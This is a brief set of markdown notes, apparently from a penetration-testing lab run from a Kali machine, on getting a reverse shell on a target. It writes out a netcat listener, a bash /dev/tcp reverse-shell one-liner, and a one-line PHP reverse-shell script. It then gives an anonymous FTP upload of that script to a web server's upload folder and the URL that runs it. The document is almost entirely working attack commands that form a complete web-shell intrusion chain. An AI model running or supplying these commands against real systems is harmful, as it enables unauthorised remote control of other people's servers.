### Connect to Target using Bash Shell and Netcat
* Setup a netcat listener on host device: `nc -nlvp 4449`
* Connect to the target server via SSH
* Create a shell to connect with the nc listener: `/bin/bash -i >& /dev/tcp/10.0.99.162/4449 0>&1` (the IP is the DHCP IP from the host kali machine)

### Upload New Reverse Shell PHP Script
* PHP Script: `<?php $shell = exec("/bin/bash -i >& /dev/tcp/10.0.99.107/4449 0>&1"); ?>`
* Upload the PHP script: `ftp-upload -h 10.0.5.25 -u anonymous --password 123 -d /upload/ zdfgh.php`
* Navigate to the script via web browser: `http://10.0.5.25/upload/zdfgh.php`
* Look at the nc listener on the host kali machine and a reverse bash shell should be connected with the target